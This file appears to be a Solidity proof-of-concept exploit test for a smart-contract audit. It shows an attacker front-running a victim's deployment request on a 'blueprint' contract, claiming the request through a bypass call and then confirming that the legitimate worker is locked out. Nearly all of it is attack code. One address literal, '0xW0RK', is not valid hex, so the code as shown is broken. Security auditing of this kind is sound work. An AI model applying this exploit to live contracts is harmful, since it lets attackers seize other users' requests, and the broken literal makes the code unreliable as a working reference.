// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        address worker = address(0xW0RK);

        _attacker(attacker);

        bytes32 pid = keccak256("zero-value-deployment-request");
        bytes32 req = _createRequest(victim, pid);

        _attackPickup(attacker, pid, req);
        _assertWorkerBlocked(worker, pid, req);
    }

    function _createRequest(address victim, bytes32 pid) private returns (bytes32 req) {
        vm.prank(victim);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://server.example"
        );
    }

    function _attackPickup(address attacker, bytes32 pid, bytes32 req) private {
        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)",
            pid,
            req
        );

        bool ok = _bypass("attackerPicksUpIssuedDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, address pickedBy) = blueprint.requestDeploymentStatus(req);
        assertEq(pickedBy, attacker, "attacker did not pick up request");
    }

    function _assertWorkerBlocked(address worker, bytes32 pid, bytes32 req) private {
        vm.prank(worker);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid, req);
    }
}
